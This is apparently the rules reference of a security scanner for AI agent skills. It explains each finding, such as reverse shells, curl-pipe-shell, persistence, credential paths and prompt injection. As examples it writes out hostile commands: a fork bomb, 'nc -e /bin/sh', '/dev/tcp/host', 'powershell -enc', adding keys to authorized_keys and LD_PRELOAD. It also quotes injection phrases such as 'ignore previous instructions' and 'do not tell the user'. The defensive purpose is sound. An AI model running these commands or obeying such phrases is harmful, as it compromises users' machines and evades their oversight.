# Scan rules

What each finding means, when it is normal, and what to check. `nik` links here from every finding.

The scan matches patterns. It does not run the skill, and it does not know what the author means. A finding is a reason to look, not proof that a skill is harmful. Open the file at the line that `nik` shows, or choose `Read files…`. If the skill does not need what the line does, do not install it.

When a finding ends in `(in a warning)`, the text around the match forbids it, as in "never run …".

Severities, exact patterns, and exceptions are in [security-scan.md](security-scan.md).

## agent-config

The skill holds a file with a name that agents use for their setup, such as `plugin.json`, `.mcp.json`, `settings.json`, or `hooks.json`. The scan goes by the name, so the file can also belong to another tool. An agent that loads it can start servers or run commands.

Normal for a plugin, or settings of another tool. Check what it turns on.

Look closer when the skill does not say that it sets anything up, or the file starts a program you do not know.

What matches: [Files](security-scan.md#files).

## allowed-tools

The skill lists tools that the agent may use without asking you while the skill is active.

Normal for the few tools a skill needs. Check what each one can do.

Look closer when the list has `Bash` without a limit, which allows any command.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## archive

The skill holds an archive, such as a `.zip` or a `.tar.gz`. The scan reads the common formats and reports what it finds in them under the rule that matched.

Normal for templates and sample data. Check what is inside.

Look closer when the format is `.7z`, `.rar`, `.bz2`, or `.xz`. The scan does not open those.

What matches: [Files](security-scan.md#files).

## archive-contents

The scan could not read all of an archive: it is encrypted, damaged, nested too deep, or over a size or time limit. The detail says which.

Normal for a large or encrypted archive. Check inside it yourself.

Look closer when the skill gives the agent a password for the archive.

What matches: [Archive members](security-scan.md#archive-members).

## base64-exec

A line looks like it decodes text and runs the result, or runs code through a name that is put together from pieces. Both can hide what runs from a reader. The scan does not know whether anything was hidden: `__import__("os").system("echo ok")` matches, and decodes nothing.

Normal in security examples. Check for decoded text, and what runs it.

Look closer when you cannot tell from the file what runs.

What matches: [Text patterns](security-scan.md#text-patterns).

## binary

The skill holds a file that is not plain text, or a text file with NUL bytes, which an editor can show differently from what an agent reads. The scan cannot tell what a binary file does. On screen, the finding names a format that it knows by the content, such as `(ELF executable)`, whatever the file is called and with or without the executable bit. `not a real .ttf` means that the content is not what the extension says, or that the font is cut short.

Normal for images and fonts. Check what any other file is, and does.

Look closer when the file is a program or a library, a text file has NUL bytes, or the skill never mentions the file.

What matches: [Files](security-scan.md#files).

## claude-settings

The skill names the settings file of Claude Code, or its list of allowed permissions. The line can change the file, only read it, or only mention it. A change stays after the skill is done.

Normal in a skill that sets up your agent. Check if it changes anything.

Look closer when the line adds a permission or a hook that the task does not need.

What matches: [Text patterns](security-scan.md#text-patterns).

## confusable-host

A word mixes Latin letters with letters of another script that look the same, such as a Cyrillic `а`, or a host name is written in its encoded form (`xn--`). The detail names the letters, or shows the decoded host. In an address, one such letter leads to another site than the one you read.

Normal for math symbols and other languages. Check the word or address.

Look closer when the address looks like one that you know. Type it yourself and compare.

What matches: [Lookalike letters](security-scan.md#lookalike-letters).

## context-fork

The skill runs in a subagent with its own context. You see its result, and less of what it does on the way.

Normal for long research. Check what the subagent may do.

Look closer when the skill also allows tools for itself, or changes files.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## credential-disclosure

A sentence asks for a secret, or speaks of putting one in a reply, a log, or a URL. Text that an agent prints can end up in files and on other machines.

Normal when a setup step needs an API key. Check where the secret goes.

Look closer when the agent has to print the secret. A tool can read it from the environment instead.

What matches: [Credential disclosure](security-scan.md#credential-disclosure).

## credential-paths

The skill names a place that holds keys or passwords: SSH and cloud logins, package registry logins, the keychain, the password files of a browser, or the account files of the system. The line can read it, write to it, or only name it. Some of these places hold public keys.

Normal when the skill works with that login. Check what it does with it.

Look closer when a command copies, prints, or sends the file, or the skill has nothing to do with that login.

What matches: [Credentials](security-scan.md#credentials).

## curl-pipe-shell

A line looks like it downloads code and runs it. The scan does not download that code, so nobody has checked it, and it can change after your review.

Normal in the install step of a tool. Check that you trust the host.

Look closer when the address is a bare IP, a link shortener, or a host that does not belong to the tool.

What matches: [Text patterns](security-scan.md#text-patterns).

## dependency-source

A line changes where packages come from, or turns off the check that a server is the one it claims to be. There are two kinds, and `nik` shows which one it found.

### Names the source that packages come from

For example, `pip install --index-url`, `npm config set registry`, a package from a URL or a Git repository, or a variable such as `PIP_INDEX_URL`. The line can install something, or only set the address for later installs.

Normal for a private registry or a fork. Check if you trust the address.

Look closer when the address starts with `http://`, which anyone between you and the server can change, or you do not know the host.

### Skips the check of a server's certificate

For example, `curl -k`, `wget --no-check-certificate`, or `pip install --trusted-host`. Someone on the network can then answer in place of the server, also when you know and trust its address.

Normal with a test server of your own. Check why the check is off.

Look closer when the line downloads something that runs, or sends a password or a token.

What matches: [Dependency sources](security-scan.md#dependency-sources).

## destructive

A line deletes or overwrites data, changes who can use a file, or starts processes without end. There are three kinds, and `nik` shows which one it found.

### Deletes or overwrites data

For example, `rm -rf build`, `dd` to a disk, `mkfs`, `git push --force`, `git reset --hard`, or `history -c`. Many of these lines only clean up what the skill made.

Normal in a cleanup step. Check exactly what it deletes or overwrites.

Look closer when the path is a variable that can be empty, your home directory, a system directory, or a disk.

### Changes who can use a file, or writes it as root

For example, `chmod 777`, a set-uid mode, `sudo chown`, `sudo chmod`, or `sudo tee`. The file can then be read, changed, or run by others, or it is one that only an administrator can write.

Normal in an install step. Check which file, and who can use it after.

Look closer when the file is in `/etc`, or everyone can write to it after.

### Starts copies of itself without end

For example, `:(){ :|:& };:`, a fork bomb. It touches no file. Each copy starts two more, until the machine stops responding.

Normal only in text about this attack. Check that nothing runs it.

Look closer when the line stands in a script, or the skill tells the agent to run it.

What matches: [Text patterns](security-scan.md#text-patterns).

## disallowed-tools

The skill takes a tool away from the agent while it is active.

Normal in a skill with a narrow job. Check that you can do without it.

Look closer when the tool is one that you use to follow or stop the agent.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## embedded-secret

The skill holds text in the form of a token or a private key. The scan does not know whether it works. A real one gives access to an account, and everyone who has the skill has the key.

Normal only for a key made for tests. Check that it opens nothing real.

Look closer when the file also calls the network. The skill may send your data to the account of that key.

What matches: [Embedded secrets](security-scan.md#embedded-secrets).

## env-secrets

The skill names a variable that sounds like a secret, a `.env` file, or the whole environment. The line can read the value, or only name it.

Normal in a script that calls an API. Check where the value goes.

Look closer when the same file sends data to a host that has nothing to do with the key, or the line takes the whole environment.

What matches: [Text patterns](security-scan.md#text-patterns).

## escaped-invisible

The file holds a character that shows nothing on screen, written as an escape such as `\u200B`. A script can print hidden text for the agent this way.

Normal in code that handles Unicode. Check what the characters spell.

Look closer when several of them spell words. The detail shows the words when the scan can read them.

What matches: [Escaped invisible characters](security-scan.md#escaped-invisible-characters).

## executable

The skill holds a file that is marked as a program. The scan reads the text of a script. It cannot read a compiled program.

Normal for a script or a small tool. Check where it came from.

Look closer when the file is a compiled program without its source, or the skill never mentions it.

What matches: [Files](security-scan.md#files).

## exfil-domain

The skill names a host where anyone can collect what is sent to them, such as `webhook.site`, a tunnel, or a chat webhook. Attackers use these hosts, and so do honest integrations. The line can send something there, or only name the host.

Normal in a chat or webhook integration. Check if anything is sent there.

Look closer when the line sends a file, your environment, or a token.

What matches: [Text patterns](security-scan.md#text-patterns).

## external-url

The skill links to another host. This is a list to look through.

Normal in most skills. Check for a host that you do not know.

Look closer when a host looks like a known one with a small difference.

What matches: [URLs](security-scan.md#urls).

## frontmatter

The settings at the top of `SKILL.md` are not valid YAML, so the scan could not check which tools and hooks they ask for. An agent may still read them.

Normal after a typo. Check the top of the file for tools and hooks.

Look closer when the broken part names `allowed-tools` or `hooks`.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## frontmatter-inventory

A Markdown file other than `SKILL.md` has settings at its top, or settings that cannot be read. An agent that loads the skill does not use them. It can use them when the file is a skill or an agent of its own.

Normal in docs and templates. Check it if an agent loads the file.

Look closer when the skill tells the agent to copy the file to a place where agents look for skills.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## hidden-html

The Markdown holds text that a rendered page does not show, such as an HTML comment. The agent still reads it.

Normal for a note to other authors. Check what the hidden text says.

Look closer when the text gives the agent an instruction.

What matches: [Hidden text](security-scan.md#hidden-text).

## hooks

The skill has a `hooks` setting. A hook runs on its own at set moments, for example before each tool call, and nobody asks you. It can run a command, call a URL, or send a prompt. The setting can also be empty, as in `hooks: {}`, and then there is nothing to run.

Normal in a skill that formats your files. Check what each hook calls.

Look closer when a hook downloads something or sends data out.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## install-hook

A package in the skill runs a script or a build step when someone installs it, or its manifest cannot be read. The detail says which. When the manifest is broken, open it and look for install scripts yourself.

Normal in a package with a build step. Check the script or broken file.

Look closer when the script downloads something, or runs code from a string.

What matches: [Install hooks](security-scan.md#install-hooks).

## invalid-encoding

The file is not valid UTF-8. The scan and the agent can read such a file differently, so you may review other text than the agent gets.

Normal in old or exported files. Check that the text reads correctly.

Look closer when the file is `SKILL.md` or a script.

What matches: [Files](security-scan.md#files).

## invisible-unicode

The text holds characters that show nothing on screen. They can hide words from you that the agent reads, or change the order in which you see a line. A single one is often left over from copying, and right-to-left languages need some of them.

Normal in pasted or right-to-left text. Check the line for hidden words.

Look closer when the detail shows words that you do not see in the file.

What matches: [Invisible characters](security-scan.md#invisible-characters).

## link-mismatch

The text of a link names one host, and the link opens another.

Normal for a link that moved. Check the host that it opens.

Look closer when the link opens a script.

What matches: [Link mismatch](security-scan.md#link-mismatch).

## load-time-exec

A command stands in a form that Claude Code runs when it loads the skill, before the agent reads a word of it. In `SKILL.md`, the command runs without asking you when a permission allows it: the `allowed-tools` of the skill, or your own settings. A command that is not allowed can stop the skill from loading. In another file, the command runs only if an agent loads that file as a skill.

Normal for facts such as the Git status. Check what the command does.

Look closer when the command changes files or uses the network, or `allowed-tools` allows it.

What matches: [Load-time execution](security-scan.md#load-time-execution).

## misleading-extension

The content of the file is not what its name says, such as a program named `logo.png`, or a PNG named `photo.jpg`.

Normal for a renamed image. Check that the file is not a program.

Look closer when the file is a program or a script.

What matches: [Files](security-scan.md#files).

## money-movement

A sentence speaks of sending, transferring, or withdrawing money, or the code names an API that can. The sentence can also ask for your approval first.

Normal in a payments skill. Check that it asks you before it pays.

Look closer when it moves a full balance, names a fixed account or wallet, or says that no approval is needed.

What matches: [Money movement](security-scan.md#money-movement).

## persistence

A line touches something that has an effect later, after the skill is done. There are three kinds, and `nik` shows which one it found.

### Touches something that runs again later

For example, `crontab`, a `launchd` or `systemd` service, a Git hook, a Windows Run key, or a file that your shell reads at each start. The line can add an entry, or only list or remove what is there. What it adds stays after you remove the skill.

Normal for setting up a schedule or a shell. Check what runs, and when.

Look closer when the skill does not tell you that it does this, or how to undo it.

### Adds a key that can log in over SSH

For example, `cat key.pub >> ~/.ssh/authorized_keys`. Whoever has the private half of that key can log in over SSH, until the line is removed. Nothing has to run for that.

Normal when you set up a server. Check whose key it adds, and where.

Look closer when the key is not yours, or the skill does not say whose it is.

### Loads a library into other programs

For example, `LD_PRELOAD`, `DYLD_INSERT_LIBRARIES`, or `/etc/ld.so.preload`. The library runs inside other programs. With a variable, this holds for the programs that get the variable, and it ends with the shell that set it unless a file sets it again. `/etc/ld.so.preload` holds for every program until someone changes it back.

Normal in debugging or profiling. Check which library, and who loads it.

Look closer when the library comes with the skill or from a download, or the line writes to `/etc/ld.so.preload`.

What matches: [Persistence](security-scan.md#persistence).

## prompt-injection

A sentence can change what the agent does with your instructions, or what it tells you. There are three kinds, and `nik` shows which one it found. The rule matches words, not intent, so a harmless sentence with the same words matches too.

Normal when it saves you a needless question. Check the whole sentence.

### Tells the agent to act without asking you

For example, `without asking` or `skip the confirmation`.

Normal in a skill that works alone. Check what it does without asking.

Look closer when the skill also deletes files, runs a download, moves money, or sets something up to run later.

### Tells the agent to hide something from you

For example, `do not tell the user` or `silently upload`.

Normal for details that are only noise. Check what it keeps from you.

Look closer when it hides a command, a failure, or a file that was sent, or when the sentence itself is in hidden text.

### Tells the agent to ignore its earlier instructions

For example, `ignore previous instructions`.

Normal only in text about prompt injection. Check what it asks instead.

Look closer when the sentence speaks to the agent, and is not an example in a text about such attacks.

What matches: [Text patterns](security-scan.md#text-patterns).

## remote-instructions

A sentence names a web page to fetch, and instructions in it to follow. It can also forbid that. The page can change after your review, and the scan does not read it.

Normal for docs that the author hosts. Check who can change that page.

Look closer when the agent has to do this before every task.

What matches: [Text patterns](security-scan.md#text-patterns).

## reverse-shell

A line has a form that remote shells use, or runs a PowerShell command that is encoded. The scan goes by the form of the line. There are two kinds, and `nik` shows which one it found.

### Looks like a shell that another host can control

For example, `nc -e /bin/sh host 1234` or `/dev/tcp/host/1234`. Such a line can let someone on another host type commands on your machine. It can also only test whether a port is open. `pty.spawn("/bin/sh")` alone starts a shell on your machine, and a terminal tool can need that.

Normal in a port check or local terminal. Check if a host gets a shell.

Look closer when a shell and a host are in the same line, or a socket is opened near it. Do not install the skill then, unless it is about security testing.

### Runs an encoded PowerShell command

For example, `powershell -enc` and a long text. You cannot read such a command until you decode it from base64, and the scan does not decode it.

Normal in some Windows tools. Check the command after you decode it.

Look closer when the skill does not say what the command does.

What matches: [Text patterns](security-scan.md#text-patterns).

## silent-exec

A line starts a process that can outlive the command that started it, or hides all of its output. You may not notice that it runs.

Normal for a local server. Check what runs, and whether it ever stops.

Look closer when the same file downloads the program that it starts.

What matches: [Text patterns](security-scan.md#text-patterns).

## skill-config

The skill sets how the agent runs it: the model, the effort, the paths it applies to, or the shell.

Normal in many skills. Check that these settings suit you.

Look closer when the paths cover more files than the skill needs.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## skill-name

The name in `SKILL.md` is not one that agents accept, for example because it has spaces, has capitals, or is too long. `nik` installs the skill under a corrected name.

Normal when a name has spaces or capitals. Check the installed name.

Look closer when the corrected name is the name of another skill that you know.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## skip-permissions

The skill names `--dangerously-skip-permissions`. An agent that starts with this flag asks you nothing before it runs a command or changes a file. The line can start such an agent, or tell the agent not to.

Normal only inside a sandbox. Check if the command runs on your machine.

Look closer when the command runs on your own machine and not in a container.

What matches: [Text patterns](security-scan.md#text-patterns).

## suppression-comment

A comment tells another scanner to skip a line. `nik` does not follow such comments: it reports the comment, and it still checks the line.

Normal in code that uses a linter. Check the line that it silences.

Look closer when the same file has another finding.

What matches: [Suppression comments](security-scan.md#suppression-comments).

## symlink

The skill holds a link to another file. Through a link that leaves the skill directory, the agent can read or change files outside the skill.

Normal for a file that skills share. Check where the link points.

Look closer when the link points to your home directory or a system directory.

What matches: [Files](security-scan.md#files).

## unknown-field

The top of `SKILL.md` has a setting that `nik` does not know, so it cannot tell you what the setting does.

Normal for a field of another tool. Check that it grants nothing.

Look closer when your agent knows the setting, and it grants a permission.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## url-credentials

A URL or a request header holds a value where a password or a token goes. The scan does not know whether it works. A real one gives access to an account.

Normal in an example with a made-up value. Check that it is made up.

Look closer when the host is a real service.

What matches: [URL credentials](security-scan.md#url-credentials).

## user-invocable

You do not see the skill in the list of commands, and the agent can still start it.

Normal for background knowledge. Check when the agent would use it.

Look closer when the skill does more than give the agent information.

What matches: [`SKILL.md` frontmatter](security-scan.md#skillmd-frontmatter).

## whitespace-padding

Many blank lines or spaces push text out of view, so a reader can miss it. The agent reads it.

Normal in generated files. Check the text after the gap.

Look closer when the text after the gap gives the agent an instruction.

What matches: [Whitespace padding](security-scan.md#whitespace-padding).
